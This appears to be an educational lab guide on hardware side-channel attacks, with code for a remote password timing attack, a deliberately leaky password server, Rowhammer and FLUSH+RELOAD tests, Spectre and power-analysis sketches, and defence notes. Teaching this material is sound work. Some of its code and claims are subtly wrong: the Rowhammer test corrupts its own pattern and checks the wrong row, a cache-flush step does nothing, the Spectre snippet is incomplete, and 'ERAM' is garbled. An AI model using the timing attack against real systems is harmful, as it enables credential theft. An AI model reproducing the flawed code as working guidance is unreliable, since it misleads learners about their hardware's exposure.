# Hardware Side-Channel Attacks — Lab

## Overview

Side-channel attacks exploit physical characteristics of hardware — timing, power consumption, electromagnetic emissions, heat, and sound — to extract secrets that software defenses can't protect. All labs against your **own hardware** (use an Arduino or a simple circuit).

---

## 1. Types of Side Channels

| Channel | What's Measured | What Can Be Extracted |
|---|---|---|
| **Timing** | Execution time | AES keys, password comparison |
| **Power** | Current draw | AES keys, CPU operations |
| **EM** | Electromagnetic radiation | AES keys, display content |
| **Acoustic** | Sound/vibration | RSA keys, keystrokes |
| **Thermal** | Heat dissipation | Recent keystrokes, data patterns |
| **Optical** | Light emission | Display content, LED status |
| **Cache** | Cache timing | AES keys, KASLR bypass |
| **Page fault** | Memory access patterns | Kernel addresses |

---

## 2. Timing Attack — Password Comparison

If a password check fails on the first wrong character, it's fast. If it fails on the 8th character, it's measurably slower.

### Vulnerable comparison

```c
// Vulnerable — byte-by-byte comparison
int check_password(const char *input) {
    const char *secret = "supersecret123";
    for (int i = 0; i < 15; i++) {
        if (input[i] != secret[i])
            return 0;  // Returns EARLY on first mismatch
        _delay(1);  // Simulate work per character
    }
    return 1;
}
```

### Timing attack exploit

```python
#!/usr/bin/env python3
# timing_attack.py
import time
import socket

def check_character(base_password, char_to_test):
    """Test a single character position by timing"""
    test_password = base_password + char_to_test + "A" * (15 - len(base_password) - 1)
    
    sock = socket.socket()
    sock.connect(("target", 9999))
    
    start = time.perf_counter()
    sock.send(test_password.encode())
    result = sock.recv(1024)
    elapsed = time.perf_counter() - start
    
    sock.close()
    return elapsed

# Find password character by character
known = ""
charset = "abcdefghijklmnopqrstuvwxyz0123456789"

for pos in range(15):
    timings = {}
    for char in charset:
        elapsed = check_character(known, char)
        timings[char] = elapsed
    
    # The character with highest average time is correct
    best = max(timings, key=timings.get)
    known += best
    print(f"Password so far: {known}")
```

---

## 3. Power Analysis Attack (DPA/SPA)

Simple Power Analysis (SPA) and Differential Power Analysis (DPA) can recover AES keys by measuring current draw during encryption.

### Setup with Arduino

```cpp
// AES on Arduino — power trace target
#include <AES.h>

AES aes;

void setup() {
    Serial.begin(115200);
}

void loop() {
    unsigned char key[16] = {0x2b, 0x7e, 0x15, 0x16, 0x28, 0xae, 0xd2, 0xa6,
                             0xab, 0xf7, 0x15, 0x88, 0x09, 0xcf, 0x4f, 0x3c};
    unsigned char plaintext[16] = {0x32, 0x43, 0xf6, 0xa8, 0x88, 0x5a, 0x30, 0x8d,
                                   0x31, 0x31, 0x98, 0xa2, 0xe0, 0x37, 0x07, 0x34};
    unsigned char ciphertext[16];
    
    aes.set_key(key, 16);
    aes.encrypt(plaintext, ciphertext);
    
    delay(1000);
}
```

### Capture power trace

```bash
# Hardware needed:
# - Resistor (50 ohm) in series with power line
# - Oscilloscope or audio interface measuring voltage across resistor
# - Arduino running AES encryption

# The power trace shows voltage fluctuations
# Each AES round produces a distinct pattern
# Key-dependent operations cause measurable differences
```

### Analyze power trace

```python
#!/usr/bin/env python3
# Simple power analysis trace viewer
import numpy as np
import matplotlib.pyplot as plt

# Load trace captured from oscilloscope
trace = np.loadtxt("power_trace.csv")

# Plot
plt.figure(figsize=(12, 4))
plt.plot(trace)
plt.xlabel("Sample")
plt.ylabel("Voltage (proportional to power)")
plt.title("AES Encryption Power Trace")
plt.axvspan(0, 50, alpha=0.3, color='red', label='Key schedule')
plt.axvspan(50, 350, alpha=0.3, color='blue', label='AES rounds')
plt.legend()
plt.show()

# Each AES round has a distinctive pattern of 10 peaks (for AES-128)
# The first round peak heights correlate with key byte values
```

---

## 4. Rowhammer Attack

Repeatedly accessing DRAM rows causes bit flips in adjacent rows — without physical access.

### How it works

```
Row 0: Repeatedly opened/closed (hammered)
Row 1: Bit flips due to electrical interference
Row 2: Repeatedly opened/closed (hammered)
```

### Rowhammer test

```c
// rowhammer_test.c — Check if your system is vulnerable
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <sys/mman.h>

volatile uint64_t *buffer;

int main() {
    // Allocate 2MB of physically contiguous memory
    buffer = mmap(NULL, 2 * 1024 * 1024,
                  PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_HUGETLB,
                  -1, 0);
    
    if (buffer == MAP_FAILED) {
        printf("Not vulnerable (no huge pages)\n");
        return 0;
    }
    
    // Write pattern
    for (int i = 0; i < 256 * 1024; i++) {
        buffer[i] = 0xFFFFFFFFFFFFFFFF;
    }
    
    // Hammer rows (CLFLUSH + repeated access)
    for (int i = 0; i < 10000000; i++) {
        _mm_clflush(&buffer[0]);
        _mm_clflush(&buffer[2]);
        buffer[0] ^= 1;
        buffer[2] ^= 1;
        _mm_mfence();
    }
    
    // Check for bit flips in row 1
    uint64_t corrupted = 0;
    for (int i = 0; i < 256; i++) {
        if (buffer[1024 + i] != 0xFFFFFFFFFFFFFFFF) {
            corrupted++;
            printf("Bit flip at offset %d: 0x%lx\n", i, buffer[1024 + i]);
        }
    }
    
    printf("Bit flips detected: %lu\n", corrupted);
    return 0;
}
```

---

## 5. Spectre & Meltdown (CPU Side-Channel)

Spectre exploits speculative execution — the CPU "guesses" which branch to take and leaves traces in the cache.

### Spectre v1 — Branch Prediction

```c
// Spectre v1 — leak kernel memory via cache timing
// Simplified concept

unsigned char probe_array[256 * 4096];
int malicious_x = 0;  // Read from kernel memory (out of bounds)

// Train branch predictor
if (x < array1_size) {
    // speculative execution reaches here even with malicious x
    temp &= probe_array[array2[array1[x] * 512]];
}
```

### Cache timing — FLUSH+RELOAD

```c
// FLUSH+RELOAD — detect which memory address was accessed
// 1. FLUSH a cache line
// 2. Wait for victim to run
// 3. RELOAD — measure time to reload
//    Fast = victim accessed this address
//    Slow = victim didn't access

#include <x86intrin.h>

unsigned long probe(char *addr) {
    unsigned long time;
    _mm_clflush(addr);  // Flush from cache
    _mm_mfence();
    _mm_lfence();
    
    time = __rdtsc();   // Start timing
    volatile char temp = *addr;
    time = __rdtsc() - time;  // End timing
    
    return time;
}
```

---

## 6. Acoustic Cryptanalysis

RSA key generation and signing create different sounds from the CPU voltage regulators.

```bash
# Record CPU sound during RSA signing
arecord -d 60 -f CD cpu_rsa.wav

# Analyze spectrogram
# Different operations have distinct acoustic signatures
# High-pitched whine during heavy computation
# Lower pitch during memory access
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# Hardware side-channel lab

echo "========================================="
echo "Hardware Side-Channel Attacks Lab"
echo "========================================="

# 1. Check for Rowhammer vulnerability
echo ""
echo "[1] Rowhammer test..."
if gcc -o /tmp/rowhammer rowhammer_test.c 2>/dev/null; then
    echo "  Compiled. Run: /tmp/rowhammer"
else
    echo "  Rowhammer test requires root + huge pages"
fi

# 2. Cache timing test
echo ""
echo "[2] Cache timing measurement..."
python3 -c "
import time
import array

# Create probe array
probe = bytearray(256 * 4096)

# Load into cache
for i in range(0, len(probe), 64):
    _ = probe[i]

# Time access to cached memory
start = time.perf_counter_ns()
_ = probe[0]
cached_time = time.perf_counter_ns() - start

# Flush and time again
import ctypes
libc = ctypes.CDLL('libc.so.6')
libc.system('')
start = time.perf_counter_ns()
_ = probe[1]
uncached_time = time.perf_counter_ns() - start

print(f'  Cached access:   {cached_time} ns')
print(f'  Uncached access: {uncached_time} ns')
print(f'  Difference:      {uncached_time - cached_time} ns')
print(f'  Cache side-channel feasible: {uncached_time > cached_time * 1.5}')
"

# 3. Timing attack demo
echo ""
echo "[3] Timing attack demo..."
cat > /tmp/timing_server.py << 'EOF'
import socket, time

SECRET = "supersecret123"

def check_pwd(input_pwd):
    for i in range(len(SECRET)):
        if i >= len(input_pwd) or input_pwd[i] != SECRET[i]:
            return False
        time.sleep(0.01 + (ord(SECRET[i]) * 0.0001))  # Timing leak
    return True

server = socket.socket()
server.bind(('0.0.0.0', 9999))
server.listen(1)
print("Timing server on port 9999")

while True:
    client, addr = server.accept()
    data = client.recv(1024).decode().strip()
    result = check_pwd(data)
    client.send(b"OK" if result else b"NO")
    client.close()
EOF

echo "  Run: python3 /tmp/timing_server.py &"
echo "  Then run timing_attack.py from the guide"

# 4. Power analysis preparation
echo ""
echo "[4] Power analysis setup:"
echo "  Hardware needed:"
echo "    - Arduino/Uno running AES encryption"
echo "    - 50 ohm resistor in series with VCC"
echo "    - Oscilloscope or audio interface"
echo "    - Python with numpy/scipy for analysis"

echo ""
echo "[+] Lab complete."
```

---

## Side-Channel Tools

| Tool | Purpose |
|---|---|
| **ChipWhisperer** | Power analysis platform (open-source) |
| **Scopes** (PicoScope, ADALM2000) | USB oscilloscopes for trace capture |
| **Meltdown/Spectre PoC** | Proof-of-concept CPU side-channel exploits |
| **Rowhammer tester** | Test DRAM bit flip vulnerability |
| **Flush+Reload** | Cache timing side-channel toolkit |
| **Riscure Inspector** | Commercial side-channel analysis (expensive) |

---

## Defense Notes

- **Constant-time programming** — avoid data-dependent execution paths
- **Cache line flushing** — clear sensitive data from cache after use
- **ERAM (ECC RAM)** — detects Rowhammer bit flips
- **Meltdown/Spectre mitigations** — kernel page table isolation (KPTI), microcode updates
- **Shielding** — EM shielding prevents electromagnetic leakage
- **Power filtering** — voltage regulators can mask power signatures
- **After this lab**: run a Rowhammer test on your own system and a Spectre/Meltdown checker to understand your hardware exposure
